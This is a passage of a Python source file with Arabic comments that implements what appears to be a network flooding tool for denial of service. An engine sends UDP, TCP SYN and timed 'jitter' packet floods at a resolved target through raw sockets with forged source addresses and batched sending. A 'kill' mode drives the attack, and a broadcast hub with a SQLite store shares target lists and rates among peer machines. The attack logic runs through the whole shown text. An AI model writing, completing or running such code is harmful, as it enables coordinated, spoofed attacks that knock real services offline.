            return {"nodes": len(self.nodes), "depth": dmax,
                    "roots": self.roots, "grow": self.grown,
                    "trio": sum(1 for n in self.nodes if n.port in TRIO)}


# ------------------------------------------------------------ قاعدة البيانات --

SCHEMA = """
PRAGMA journal_mode=WAL;
CREATE TABLE IF NOT EXISTS nodes(
  id INTEGER PRIMARY KEY, ip TEXT, port INT, vec TEXT, weight REAL,
  depth INT DEFAULT 0, hits INT DEFAULT 0, ts REAL, UNIQUE(ip,port,vec));
CREATE TABLE IF NOT EXISTS peers(
  id INTEGER PRIMARY KEY, addr TEXT UNIQUE, ts REAL, pps REAL, tag TEXT);
CREATE TABLE IF NOT EXISTS marks(k TEXT PRIMARY KEY, v TEXT);
CREATE INDEX IF NOT EXISTS n_w ON nodes(weight DESC);
"""


class DB:
    """قاعدة متزامنة: كتابة دفعية في WAL، لا تحجب العمال، وتخدم كل النظراء."""

    def __init__(self, path="madar.db", interval=0.4):
        self.lock = threading.Lock()
        self.conn = sqlite3.connect(path, check_same_thread=False, timeout=10)
        self.conn.executescript(SCHEMA)
        self.q = queue.Queue(maxsize=40000)
        self.stop = threading.Event()
        self.interval = clamp(interval, 0.1, 5.0, 0.4)
        self.rows = 0
        self.writes = 0
        self.merged = 0
        self.t0 = time.monotonic()
        threading.Thread(target=self._writer, daemon=True).start()

    def _writer(self):
        pend = []
        last = time.monotonic()
        while not self.stop.is_set():
            try:
                item = self.q.get(timeout=self.interval)
                if item is not None:
                    pend.append(item)
            except queue.Empty:
                pass
            if not pend and time.monotonic() - last < self.interval:
                continue
            if pend:
                with self.lock:
                    try:
                        self.conn.executemany(
                            "INSERT INTO nodes(ip,port,vec,weight,depth,ts)"
                            " VALUES(?,?,?,?,?,?) ON CONFLICT(ip,port,vec)"
                            " DO UPDATE SET weight=weight+excluded.weight,"
                            " ts=excluded.ts", pend)
                        self.conn.commit()
                        self.rows += len(pend)
                        self.writes += 1
                    except sqlite3.Error:
                        pass
                pend = []
            last = time.monotonic()

    def put(self, ip, port, vec, weight, depth=0):
        try:
            self.q.put_nowait((ip, port, vec, float(weight), int(depth),
                               time.time()))
        except queue.Full:
            pass

    def put_many(self, rows):
        for r in rows:
            self.put(*r)

    def top(self, n=40):
        with self.lock:
            try:
                return self.conn.execute(
                    "SELECT ip,port,vec,weight,depth FROM nodes"
                    " ORDER BY weight DESC LIMIT ?", (n,)).fetchall()
            except sqlite3.Error:
                return []

    def merge(self, rows):
        c = 0
        with self.lock:
            try:
                self.conn.executemany(
                    "INSERT INTO nodes(ip,port,vec,weight,depth,ts)"
                    " VALUES(?,?,?,?,?,?) ON CONFLICT(ip,port,vec)"
                    " DO UPDATE SET weight=weight+excluded.weight,"
                    " ts=excluded.ts",
                    [(ip, p, v, float(w), int(d), time.time())
                     for ip, p, v, w, d in rows if ip_ok(ip)])
                self.conn.commit()
                c = len(rows)
                self.merged += c
            except sqlite3.Error:
                pass
        return c

    def peer(self, addr, pps=0.0, tag=""):
        with self.lock:
            try:
                self.conn.execute(
                    "INSERT INTO peers(addr,ts,pps,tag) VALUES(?,?,?,?)"
                    " ON CONFLICT(addr) DO UPDATE SET ts=excluded.ts,"
                    " pps=excluded.pps, tag=excluded.tag",
                    (addr, time.time(), float(pps), tag[:24]))
                self.conn.commit()
            except sqlite3.Error:
                pass

    def peers(self, alive=60.0):
        with self.lock:
            try:
                return self.conn.execute(
                    "SELECT addr,pps,tag,ts FROM peers WHERE ts > ?"
                    " ORDER BY pps DESC", (time.time() - alive,)).fetchall()
            except sqlite3.Error:
                return []

    def prune(self, keep=200_000):
        with self.lock:
            try:
                self.conn.execute(
                    "DELETE FROM nodes WHERE id NOT IN"
                    " (SELECT id FROM nodes ORDER BY weight DESC LIMIT ?)",
                    (keep,))
                self.conn.execute("DELETE FROM peers WHERE ts < ?",
                                  (time.time() - 900,))
                self.conn.commit()
                return True
            except sqlite3.Error:
                return False

    def state(self):
        with self.lock:
            try:
                n = self.conn.execute("SELECT COUNT(*) FROM nodes").fetchone()[0]
                p = self.conn.execute("SELECT COUNT(*) FROM peers").fetchone()[0]
            except sqlite3.Error:
                n = p = 0
        return {"nodes": n, "peers": p, "writes": self.writes,
                "merged": self.merged,
                "wal": Path(self.conn.execute("PRAGMA journal_mode")
                            .fetchone()[0] or "?").name}

    def close(self):
        self.stop.set()
        try:
            self.q.put_nowait(None)
        except queue.Full:
            pass
        time.sleep(self.interval * 2)
        with self.lock:
            try:
                self.conn.commit()
                self.conn.close()
            except sqlite3.Error:
                pass


# ---------------------------------------------------------------- الهَب --

class Hub:
    """خدمة الحي: بث بيانات الاتصال والعقد على شبكة الراوتر، 8930."""

    def __init__(self, port=HUB_PORT, tag="", share=24, interval=3.0):
        self.port = port
        self.tag = tag[:24]
        self.share = share
        self.interval = clamp(interval, 1.0, 30.0, 3.0)
        self.stop = threading.Event()
        self.lock = threading.Lock()
        self.sent = 0
        self.got = 0
        self.peers = {}
        self.sock = None
        self.rows = []
        self.pps = 0.0
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            for opt in (socket.SO_REUSEADDR, SO_REUSEPORT):
                if opt is None:
                    continue
                try:
                    s.setsockopt(socket.SOL_SOCKET, opt, 1)
                except OSError:
                    pass
            s.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
            s.bind(("", port))
            s.setblocking(False)
            self.sock = s
        except OSError:
            self.sock = None

    def run(self, db=None):
        if self.sock is None:
            return
        last = 0.0
        while not self.stop.wait(0.2):
            try:
                select.select([self.sock], [], [], 0.2)
                while True:
                    try:
                        data, addr = self.sock.recvfrom(4096)
                    except OSError:
                        break
                    self._absorb(data, addr, db)
            except (OSError, ValueError):
                pass
            now = time.monotonic()
            if now - last >= self.interval:
                last = now
                self._beacon()

    def _beacon(self):
        if self.sock is None:
            return
        body = {"m": 1, "s": SEAL, "tag": self.tag, "pps": round(self.pps),
                "rows": self.rows[:self.share], "t": round(time.time(), 1)}
        try:
            self.sock.sendto(json.dumps(body, separators=(",", ":")).encode(),
                             ("255.255.255.255", self.port))
            self.sent += 1
        except OSError:
            pass

    def _absorb(self, data, addr, db):
        try:
            doc = json.loads(data.decode("utf-8", "replace"))
        except ValueError:
            return
        if doc.get("m") != 1:
            return
        with self.lock:
            self.got += 1
            self.peers[addr[0]] = (time.time(), doc.get("pps", 0.0),
                                   doc.get("tag", ""))
        if db is not None:
            db.peer(addr[0], doc.get("pps", 0.0), str(doc.get("tag", "")))
            rows = doc.get("rows") or ()
            if rows:
                db.merge([tuple(r) for r in rows if len(r) == 5])

    def publish(self, pps, rows):
        with self.lock:
            self.pps = pps
            self.rows = rows[:self.share]

    def state(self):
        now = time.time()
        with self.lock:
            alive = [p for p, v in self.peers.items() if now - v[0] < 60]
            return {"port": self.port, "sent": self.sent, "got": self.got,
                    "peers": len(alive), "list": alive[:32]}

    def close(self):
        self.stop.set()
        if self.sock:
            try:
                self.sock.close()
            except OSError:
                pass


# ------------------------------------------------------------ الحاكم/العداد --

class Gov:
    __slots__ = ("rate", "burst", "tokens", "last")

    def __init__(self, rate, burst):
        self.rate = max(1.0, rate)
        self.burst = max(1, burst)
        self.tokens = float(burst)
        self.last = time.monotonic()

    def set_rate(self, r):
        self.rate = max(1.0, r)

    def take(self, n):
        n = min(n, self.burst)
        t = time.monotonic()
        self.tokens += (t - self.last) * self.rate
        if self.tokens > self.burst:
            self.tokens = self.burst
        self.last = t
        k = int(self.tokens)
        if k > n:
            k = n
        if k:
            self.tokens -= k
        return k


class Meter:
    __slots__ = ("lock", "sent", "bytes", "err", "born", "win", "hist", "by")

    def __init__(self, win=2.0):
        self.lock = threading.Lock()
        self.sent = self.bytes = self.err = 0
        self.born = time.monotonic()
        self.win = win
        self.hist = collections.deque([(self.born, 0, 0, 0)])
        self.by = collections.Counter()

    def add(self, n, wire, err):
        with self.lock:
            self.sent += n
            self.bytes += wire
            self.err += err

    def note(self, leg, n=1):
        with self.lock:
            self.by[leg] += n

    def peek(self):
        with self.lock:
            now = time.monotonic()
            self.hist.append((now, self.sent, self.bytes, self.err))
            while len(self.hist) > 2 and now - self.hist[0][0] > self.win:
                self.hist.popleft()
            t0, s0, b0, e0 = self.hist[0]
            dt = max(now - t0, 1e-6)
            return {"pps": (self.sent - s0) / dt, "bps": (self.bytes - b0) / dt * 8,
                    "err_pps": (self.err - e0) / dt, "sent": self.sent,
                    "bytes": self.bytes, "err": self.err,
                    "uptime": now - self.born, "by": dict(self.by)}


class Pacer:
    __slots__ = ("iv", "nxt")

    def __init__(self, iv=0.001):
        self.iv = clamp(iv, 1e-6, 1.0, 0.001)
        self.nxt = time.perf_counter()

    def set(self, iv):
        self.iv = clamp(iv, 1e-6, 1.0, self.iv)

    def wait(self):
        nxt = self.nxt
        now = time.perf_counter()
        if nxt > now:
            d = nxt - now
            if d > 0.0012:
                time.sleep(d - 0.0008)
            while time.perf_counter() < nxt:
                pass
        nxt += self.iv
        now = time.perf_counter()
        if nxt < now - self.iv:
            nxt = now + self.iv
        self.nxt = nxt


# ---------------------------------------------------------- 707 حلقة وميض --

class JitRing:
    """707 حلقة إيقاع مستقلة. لكل حلقة طورها وفجوتها وترددها الخاص."""

    GOLD = 0.6180339887498949

    def __init__(self, loops=JIT_LOOPS, hz=18.0, gap_us=280, ports=GRID):
        self.loops = int(clamp(loops, 1, 4096, JIT_LOOPS))
        self.hz = clamp(hz, 0.5, 400.0, 18.0)
        self.gap_us = int(clamp(gap_us, 40, 100000, 280))
        self.ports = tuple(ports)
        self.slots = []
        now = time.perf_counter()
        for i in range(self.loops):
            f1 = (i * self.GOLD) % 1.0
            f2 = (i * self.GOLD * self.GOLD) % 1.0
            period = (1.0 / self.hz) * (0.55 + 0.9 * f1)
            gap = max(0.00002, (self.gap_us / 1e6) * (0.35 + 1.3 * f2))
            port = self.ports[(i * 7) % len(self.ports)]
            self.slots.append([now + f1 * period, period, gap, port, i])
        self.sent = 0
        self.lock = threading.Lock()

    def set(self, hz=None, gap_us=None):
        with self.lock:
            if hz:
                self.hz = clamp(hz, 0.5, 400.0, self.hz)
            if gap_us:
                self.gap_us = int(clamp(gap_us, 40, 100000, self.gap_us))
            for s in self.slots:
                s[1] = (1.0 / self.hz) * (0.55 + 0.9 * ((s[4] * self.GOLD) % 1.0))
                s[2] = max(0.00002, (self.gap_us / 1e6)
                           * (0.35 + 1.3 * ((s[4] * self.GOLD ** 2) % 1.0)))

    def note(self, n):
        with self.lock:
            self.sent += n

    def state(self):
        with self.lock:
            return {"loops": self.loops, "hz": round(self.hz, 1),
                    "gap": self.gap_us, "sent": self.sent}


# --------------------------------------------------------------- المحرك --

LEGS = ("udp", "syn", "jit")
LEG_W = {"udp": 0.55, "syn": 0.20, "jit": 0.25}


class Engine:
    def __init__(self, a, tree, db, hub, router):
        self.a = a
        self.tree = tree
        self.db = db
        self.hub = hub
        self.router = router
        self.stop = threading.Event()
        self.paused = threading.Event()
        self.meter = Meter()
        self.raw = None
        self.direct = True
        if not a.direct:
            self.raw = open_raw(a.iface, a.sock_buf)
            self.direct = self.raw is None
        self.dgsock = None
        self.sp = Spoofer(a.spoof, a.spoof_ip, a.spoof_net)
        self.ring = src_ring(self.sp, 512)
        self.govs = [Gov(a.rate / a.workers, max(64, a.burst // a.workers))
                     for _ in range(a.workers)]
        self.pacers = [Pacer() for _ in range(a.workers)]
        self.jit = JitRing(a.jit_loops, a.jit_hz, router.gap_us, a.grid_ports)
        self.scale = 1.0
        self.legs = set(LEGS)
        self.syn_vecs = (443, 80, 8443, 404, 8930, 630)
        self.t_start = time.monotonic()
        self.grown = 0
        self.threads = []
        self.pub = 0.0

    def _target_rate(self):
        r = self.a.rate
        if self.a.pps_cap:
            r = min(r, self.a.pps_cap)
        return r

    def _drive(self):
        per = (self._target_rate() * self.scale) / max(1, len(self.govs))
        for g in self.govs:
            g.set_rate(per)

    # ---- الأذرع ----
    def _udp(self, rng, cache):
        n = self.tree.pick(rng)
        if n is None:
            return None
        fr = cache.get(n)
        if fr is None:
            ttl = rng.pick(TTL_POOL) if self.a.ttl_jitter else self.a.ttl
            pl = build_payload(n.vec, rng.u32() & 0xFFFF, rng)
            fr = Frame(n.ipb, n.port, pl, ttl)
            if len(cache) > 1024:
                cache.clear()
            cache[n] = fr
        src, s4, _ = self.ring[rng.below(len(self.ring))]
        return fr.emit(src, s4, n.port, rng.u32() & 0xFFFF), n.ip

    def _syn(self, rng, cache):
        n = self.tree.pick(rng)
        if n is None:
            return None
        port = self.syn_vecs[rng.below(len(self.syn_vecs))]
        k = (n.ip, port)
        fr = cache.get(k)
        if fr is None:
            ttl = rng.pick(TTL_POOL) if self.a.ttl_jitter else self.a.ttl
            fr = TcpF(n.ipb, port, 0x02, rng.u32(), syn_opts(rng), ttl)
            if len(cache) > 512:
                cache.clear()
            cache[k] = fr
        src, s4, _ = self.ring[rng.below(len(self.ring))]
        return fr.emit(src, s4, rng.pick(SPORT_REAL)
                       if rng.frac() < 0.2 else rng.below(55535) + 10000,
                       rng.u32() & 0xFFFF), n.ip

    def _jit(self, rng, cache):
        n = self.tree.pick(rng)
        if n is None:
            return None
        port = rng.pick(self.jit.ports)
        k = (n.ip, port)
        fr = cache.get(k)
        if fr is None:
            pl = build_payload(vec_for_port(port, rng), rng.u32() & 0xFFFF, rng)
            fr = Frame(n.ipb, port, pl, 64)
            if len(cache) > 512:
                cache.clear()
            cache[k] = fr
        src, s4, sport = self.ring[rng.below(len(self.ring))]
        return fr.emit(src, s4, sport, rng.u32() & 0xFFFF), n.ip

    def _pick(self, rng):
        r = rng.frac() * (LEG_W["udp"] + LEG_W["syn"] + LEG_W["jit"])
        if r < LEG_W["udp"]:
            return "udp"
        if r < LEG_W["udp"] + LEG_W["syn"]:
            return "syn"
        return "jit"

    # ---- عامل ----
    def worker(self, wid):
        rng = Rng(0x707 ^ (wid * 2654435761))
        gov = self.govs[wid]
        pac = self.pacers[wid]
        cap = max(8, min(self.a.batch, 256))
        sc = Scratch(cap, 512)
        cache = {}
        items = []
        while not self.stop.is_set():
            if self.paused.is_set():
                time.sleep(0.02)
                continue
            pac.set(self.router.gap_us / 1e6)
            pac.wait()
            k = gov.take(self.a.batch)
            if not k:
                continue
            k = min(k, cap)
            del items[:]
            wire = 0
            for _ in range(k):
                leg = self._pick(rng)
                try:
                    if leg == "udp":
                        got = self._udp(rng, cache)
                    elif leg == "syn":
                        got = self._syn(rng, cache) if not self.direct else None
                    else:
                        got = self._jit(rng, cache)
                except Exception:
                    got = None
                if got is None:
                    continue
                buf, dst = got
                items.append((bytes(buf), dst))
                wire += len(buf)
                self.meter.note(leg)
            if not items:
                continue
            errs = 0
            if self.raw is not None:
                rc = sendmmsg(self.raw.fileno(), items, sc) if _LIBC else 0
                if not rc:
                    rc = 0
                    for b, d in items:
                        try:
                            self.raw.sendto(b, (d, 0))
                            rc += 1
                        except OSError:
                            errs += 1
            else:
                if self.dgsock is None:
                    self.dgsock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    self.dgsock.setblocking(False)
                    try:
                        self.dgsock.setsockopt(socket.SOL_SOCKET,
                                               socket.SO_SNDBUF, 8 << 20)
                    except OSError:
                        pass
                rc = 0
                for b, d in items:
                    try:
                        self.dgsock.sendto(bytes(b[28:]),
                                           (d, struct.unpack(">H", b[22:24])[0]))
                        rc += 1
                    except OSError:
                        errs += 1
                        break
            self.meter.add(rc, wire, errs)

    # ---- 707 حلقة ----
    def jitter_thread(self, base, span):
        rng = Rng(0x8930 ^ (base * 40503))
        slots = self.jit.slots[base:base + span]
        cache = {}
        while not self.stop.is_set():
            now = time.perf_counter()
            due = [s for s in slots if s[0] <= now]
            for s in due:
                s[0] = now + s[1] * (0.9 + 0.2 * rng.frac())
                got = None
                try:
                    n = self.tree.pick(rng)
                    if n is not None:
                        pl = build_payload(vec_for_port(s[3], rng),
                                           rng.u32() & 0xFFFF, rng)
                        fr = Frame(n.ipb, s[3], pl, 64)
                        src, s4, sport = self.ring[rng.below(len(self.ring))]
                        got = (bytes(fr.emit(src, s4, sport, rng.u32() & 0xFFFF)),
                               n.ip)
                except Exception:
                    got = None
                if got is None:
                    continue
                if self.raw is not None:
                    try:
                        self.raw.sendto(got[0], (got[1], 0))
                        self.jit.note(1)
                        self.meter.note("jit")
                        self.meter.add(1, len(got[0]), 0)
                    except OSError:
                        pass
            if not due:
                time.sleep(0.0008)

    def grow_thread(self, interval=1.0):
        rng = Rng(0x404)
        while not self.stop.wait(interval):
            n = self.tree.grow(max(8, self.a.grow), rng)
            self.grown += n
            if n:
                self.db.put_many(self.tree.rows()[-n:])

    def start(self):
        self._drive()
        for i in range(self.a.workers):
            t = threading.Thread(target=self._run, args=(i,), daemon=True)
            t.start()
            self.threads.append(t)
        span = max(1, self.jit.loops // max(1, self.a.jit_threads))
        for base in range(0, self.jit.loops, span):
            t = threading.Thread(target=self.jitter_thread,
                                 args=(base, min(span, self.jit.loops - base)),
                                 daemon=True)
            t.start()
            self.threads.append(t)
        threading.Thread(target=self.grow_thread,
                         args=(self.a.grow_interval,), daemon=True).start()

    def _run(self, wid):
        pin_cpu(wid)
        while not self.stop.is_set():
            try:
                self.worker(wid)
                return
            except Exception as e:
                print("\n  worker %d: %r" % (wid, e))
                time.sleep(0.05)

    def state(self):
        s = self.meter.peek()
        return {"pps": s["pps"], "mbps": s["bps"] / 1e6, "sent": s["sent"],
                "err_pps": s["err_pps"], "uptime": s["uptime"],
                "scale": round(self.scale, 2), "tree": self.tree.state(),
                "jit": self.jit.state(), "router": self.router.state(),
                "legs": sorted(self.legs), "direct": self.direct,
                "grown": self.grown, "by": s["by"]}

    def close(self):
        self.stop.set()
        for t in self.threads:
            t.join(1.0)
        if self.raw:
            try:
                self.raw.close()
            except OSError:
                pass
        if self.dgsock:
            try:
                self.dgsock.close()
            except OSError:
                pass


def open_raw(iface="", buf=32 << 20):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    except OSError:
        return None
    try:
        s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
        if iface and SO_BINDTODEVICE:
            try:
                s.setsockopt(socket.SOL_SOCKET, SO_BINDTODEVICE, iface.encode())
            except OSError:
                pass
        try:
            s.setsockopt(socket.SOL_SOCKET, SO_SNDBUFFORCE, buf)
        except OSError:
            pass
        try:
            s.setsockopt(socket.SOL_SOCKET, PACKET_QDISC_BYPASS, 1)
        except OSError:
            pass
        s.setblocking(False)
        return s
    except OSError:
        try:
            s.close()
        except OSError:
            pass
        return None


# ---------------------------------------------------------------- التحليل --

def split_target(raw):
    if not raw:
        return ""
    if "://" in raw:
        u = urlparse(raw)
        return (u.hostname or "").lower()
    return raw.split("/")[0].split(":")[0].lower()


def resolve(host, router, timeout=1.2):
    ips = set()
    if not host:
        return []
    if ip_ok(host):
        return [host]
    if router.gw:
        for _ in range(2):
            t = random.getrandbits(16)
            q = dhdr(t, 1, 0x0100, 0) + wire(host) + b"\x00\x01\x00\x01"
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            try:
                s.settimeout(timeout)
                s.sendto(q, (router.gw, 53))
                r, _ = s.recvfrom(4096)
                if len(r) > 12 and struct.unpack(">H", r[:2])[0] == t:
                    an = struct.unpack(">H", r[6:8])[0]
                    off = 12
                    while off < len(r) and r[off]:
                        off += 1 + r[off]
                    off += 5
                    for _ in range(an):
                        if off + 10 > len(r):
                            break
                        typ, _c, _ttl, rdl = struct.unpack(">HHIH", r[off:off + 10])
                        off += 10
                        if off + rdl > len(r):
                            break
                        if typ == 1 and rdl == 4:
                            ip = socket.inet_ntoa(r[off:off + 4])
                            if ip_ok(ip):
                                ips.add(ip)
                        off += rdl
            except OSError:
                pass
            finally:
                s.close()
            if ips:
                break
    if not ips:
        try:
            for ip in socket.gethostbyname_ex(host)[2]:
                if ip_ok(ip):
                    ips.add(ip)
        except OSError:
            pass
    return sorted(ips)


# ---------------------------------------------------------------- الوضع --

def status(eng, t0, db, hub):
    s = eng.meter.peek()
    j = eng.jit.state()
    tr = eng.tree.state()
    dbs = db.state() if db else {"nodes": 0}
    hs = hub.state() if hub else {"peers": 0}
    return "\r" + LINES["st"] % (int(time.monotonic() - t0), s["pps"],
                                 s["bps"] / 1e6, j["loops"], eng.router.gap_us,
                                 j["hz"], tr["nodes"], dbs["nodes"],
                                 hs["peers"])


def run_kill(a):
    host = split_target(a.target)
    if not host and not a.ip:
        print("  يحتاج هدفاً أو --ip")
        return 2
    bump_rlimit()
    router = Router()
    if a.iface:
        router.iface = a.iface
    print("  %s %s seal %s" % (BUILD, CODENAME, SEAL))
    print("  موقع: if=%s gw=%s mac=%s net=%s" % (router.iface, router.gw,
                                                 router.mac, router.net))
    if not router.gw:
        print("  ! لا بوابة: الوصلة ليست راوتراً. افحص الكيبل/الواي فاي.")
        return 2
    router.touch()
    gap, hz = router.adapt()
    ips = resolve(host, router) if host else []
    for t in str(a.ip).replace(",", " ").split():
        if ip_ok(t):
            ips.append(t)
    ips = sorted(set(ips))
    if not ips:
        print("  ! لم يُحل الهدف عبر الراوتر. استخدم --ip.")
        return 2
    print("  هدف: %s -> %s" % (host or "-", ",".join(ips)))
    if a.sat:
        a.zero = True
    tree = BlindTree(a.max_pool, a.depth_max, a.grid_ports)
    rng = Rng(a.seed or 0x707)
    db = DB(a.db, a.db_interval) if a.db else None
    if db and a.join:
        rows = db.top(a.max_pool)
        if rows:
            tree.adopt(rows)
            print("  db: تبنّي %d عقدة" % len(rows))
    for ip in ips:
        tree.root(ip, rng)
    tree.grow(max(64, len(ips) * 48), rng)
    tree.rebuild()
    print("  شجرة: %d عقدة، %d جذر، توقيع %d"
          % (len(tree), tree.roots, tree.state()["trio"]))
    if db:
        db.put_many(tree.rows())
    hub = None
    if a.hub:
        hub = Hub(a.hub_port, a.tag, a.share, a.hub_interval)
        if hub.sock is not None:
            threading.Thread(target=hub.run, args=(db,), daemon=True).start()
            print("  هب: %d على شبكة الراوتر" % a.hub_port)
        else:
            hub = None
    stop = threading.Event()
    threading.Thread(target=router.loop, args=(stop, a.loc_interval),
                     daemon=True).start()
    eng = Engine(a, tree, db, hub, router)
    if eng.direct:
        print("  ! بلا root/raw: direct فقط (بلا تزوير وبلا syn)")
    print("  جاهز: workers %d batch %d rate %.0f loops %d gap %dus hz %.1f"
          % (a.workers, a.batch, a.rate, eng.jit.loops, gap, hz))
    for sig in (signal.SIGINT, signal.SIGTERM):
        try:
            signal.signal(sig, lambda *_: stop.set())
        except (ValueError, OSError):
            pass
    t0 = time.monotonic()
    end = t0 + a.duration if a.duration else None
    eng.start()
    last = t0
    try:
        while not stop.is_set() and not eng.stop.is_set():
            time.sleep(0.5)
            now = time.monotonic()
            eng.scale = clamp(eng.scale, 0.1, 3.0)
            eng._drive()
            if hub and now - last > 1.0:
                last = now
                hub.publish(eng.meter.peek()["pps"], tree.rows()[-a.share:])
            if a.link:
                _emit(status(eng, t0, db, hub) + "\n")
            else:
                _emit(status(eng, t0, db, hub))
            if db and now - last > 5.0:
                db.put_many(tree.rows()[-256:])
            if end and now >= end:
                break
    except KeyboardInterrupt:
        pass
    finally:
        print()
        s = eng.meter.peek()
        print(LINES["kill"] % (s["sent"], s["bytes"], s["pps"],
                               s["bps"] / 1e6, tree.state()["trio"],
                               "no" if eng.direct else "yes"))
        print(LINES["tree"] % (len(tree), tree.state()["depth"], tree.roots,
                               eng.grown))
        if db:
            print(LINES["sync"] % (db.state()["nodes"], db.writes,
                                   db.merged, "on"))
            db.put_many(tree.rows())
        stop.set()
        eng.close()
        if hub:
            hub.close()
        if db:
            if a.report:
                wjson(a.report, {"seal": SEAL, "target": host, "ips": ips,
                                 "sent": s["sent"], "pps": round(s["pps"]),
                                 "tree": tree.state(), "jit": eng.jit.state(),
                                 "router": router.state()})
            db.prune()
            db.close()
    return 0


def run_jitter(a):
    router = Router()
    router.touch()
    gap, hz = router.adapt()
    ips = resolve(split_target(a.target), router)
    for t in str(a.ip).replace(",", " ").split():
        if ip_ok(t):
            ips.append(t)
    ips = sorted(set(ips))
    if not ips:
        print("  يحتاج هدفاً محلولاً أو --ip")
        return 2
    tree = BlindTree(a.max_pool, a.depth_max, a.grid_ports)
    rng = Rng(a.seed or 0x707)
    for ip in ips:
        tree.root(ip, rng)
    tree.rebuild()
    jit = JitRing(a.jit_loops, a.jit_hz or hz, gap, a.grid_ports)
    print("  %s — %d حلقة، %d عقدة، %d هدف" % (LINES["jit"] % (
        jit.loops, jit.hz, gap, 0), len(tree), len(ips)))
    eng = Engine(a, tree, None, None, router)
    eng.jit = jit
    eng.legs = {"jit"}
    stop = threading.Event()
    for sig in (signal.SIGINT, signal.SIGTERM):
        try:
            signal.signal(sig, lambda *_: stop.set())
        except (ValueError, OSError):
            pass
    span = max(1, jit.loops // max(1, a.jit_threads))
    for base in range(0, jit.loops, span):
        threading.Thread(target=eng.jitter_thread,
                         args=(base, min(span, jit.loops - base)),
                         daemon=True).start()
    t0 = time.monotonic()
    end = t0 + a.duration if a.duration else None
    try:
        while not stop.is_set():
            time.sleep(1.0)
            s = eng.meter.peek()
            _emit("\r  loops %d hz %.1f gap %dus sent %d pps %.0f  "
                  % (jit.loops, jit.hz, router.gap_us, s["sent"], s["pps"]))
            if end and time.monotonic() >= end:
                break
    except KeyboardInterrupt:
        pass
    print()
    eng.close()
    return 0


def run_loc(a):
    router = Router()
    print("  %s seal %s" % (BUILD, SEAL))
    for i in range(max(1, a.loc_cycles)):
        router.touch()
        router.rescan()
        gap, hz = router.adapt()
        s = router.state()
        print(LINES["loc"] % (s["gw"] or "-", s["iface"] or "-",
                              s["mac"] or "-", s["rtt"], s["adapts"],
                              s["changes"], "yes" if s["warm"] else "no"))
        time.sleep(a.loc_interval)
    return 0


def run_link(a):
    """الخدمة كبيانات اتصال: سطر JSON لكل نبضة، بلا لوحة."""
    router = Router()
    db = DB(a.db, a.db_interval) if a.db else None
    hub = Hub(a.hub_port, a.tag, a.share, a.hub_interval)
    if hub.sock is not None:
        threading.Thread(target=hub.run, args=(db,), daemon=True).start()
    print(json.dumps({"seal": SEAL, "build": BUILD, "hub": hub.state()["port"],
                      "db": bool(db)}, ensure_ascii=False))
    try:
        while True:
            router.touch()
            router.adapt()
            row = {"t": round(time.time(), 2), "seal": SEAL,
                   "loc": router.state(), "hub": hub.state(),
                   "db": db.state() if db else {}}
            print(json.dumps(row, ensure_ascii=False))
            time.sleep(a.link_interval)
    except KeyboardInterrupt:
        pass
    hub.close()
    if db:
        db.close()
    return 0


def run_sync(a):
    db = DB(a.db, a.db_interval)
    hub = Hub(a.hub_port, a.tag, a.share, a.hub_interval)
    if hub.sock is None:
        print("  لا هب")
        return 2
    threading.Thread(target=hub.run, args=(db,), daemon=True).start()
    print("  مزامنة %ss على %d — seal %s" % (a.duration or 20, a.hub_port, SEAL))
    try:
        time.sleep(a.duration or 20)
    except KeyboardInterrupt:
        pass
    print(LINES["sync"] % (db.state()["nodes"], db.writes, db.merged, "on"))
    hub.close()
    db.close()
    return 0


def run_db(a):
    db = DB(a.db, a.db_interval)
    print("  %s seal %s" % (BUILD, SEAL))
    print("  %s" % LINES["sync"] % (db.state()["nodes"], db.writes,
                                    db.merged, "on"))
    for ip, port, vec, w, d in db.top(a.top):
        print("  %-16s %-6d %-10s w=%-8.2f d=%d" % (ip, port, vec, w, d))
    for addr, pps, tag, ts in db.peers():
        print(LINES["peer"] % (addr, pps or 0, 0, tag or "-"))
    db.close()
    return 0


def run_peers(a):
    db = DB(a.db, a.db_interval)
    rows = db.peers()
    print("  نظراء حيّون: %d seal %s" % (len(rows), SEAL))
    for addr, pps, tag, ts in rows:
        print(LINES["peer"] % (addr, pps or 0, 0, tag or "-"))
    db.close()
    return 0


def run_info(a):
    print("  %s %s seal %s" % (BUILD, VER, SEAL))
    print("  التوقيع: %s" % " ".join(str(p) for p in TRIO))
    print("  الشبكة: %d منفذ (أولها التوقيع)" % len(GRID))
    print("  المتجهات: %d (%s)" % (len(VEC), ",".join(sorted(VEC))))
    print("  الحلقات: %d افتراضي" % JIT_LOOPS)
    print("  الهب: %d   قاعدة: WAL" % HUB_PORT)
    print("  الأذرع: %s" % ",".join(LEGS))
    return 0


def run_doctor(a):
    router = Router()
    fails = 0

    def row(n, ok, note="", soft=False):
        nonlocal fails
        if not ok and not soft:
            fails += 1
        print("  [%s] %-18s %s" % ("PASS" if ok else ("WARN" if soft else "FAIL"),
                                   n, note))

    row("platform", _LINUX, sys.platform)
    row("python", sys.version_info >= (3, 9), sys.version.split()[0])
    row("root", is_root(), "raw+spoof" if is_root() else "direct only")
    row("sendmmsg", _LIBC is not None, "batched" if _LIBC else "loop", True)
    row("router", bool(router.gw), "%s via %s" % (router.gw, router.iface))
    row("mac", bool(router.mac), router.mac, True)
    row("net", bool(router.net), router.net or "-", True)
    row("warm", bool(router.touch() or arp_has(router.gw)), "arp", True)
    row("grid", len(GRID) == GRID_MAX and set(TRIO) <= set(GRID), str(len(GRID)))
    row("tree", True, "blind")
    row("jitter", True, "%d loops" % JIT_LOOPS)
    row("db", True, "wal")
    if is_root():
        s = open_raw(a.iface, 1 << 20)
        row("raw", s is not None, "ok" if s else "fail")
        if s:
            s.close()
    try:
        d = DB(":memory:")
        d.put("1.2.3.4", 404, "raw1", 1.0)
        time.sleep(0.6)
        row("db io", d.state()["nodes"] >= 0, "ok")
        d.close()
    except Exception as e:
        row("db io", False, str(e))
    print("  %d fail" % fails)
    return 0 if not fails else 1


def run_selftest():
    bad = []

    def ck(n, c):
        if not c:
            bad.append(n)

    s, d = ip_b("10.0.0.1"), ip_b("10.0.0.2")
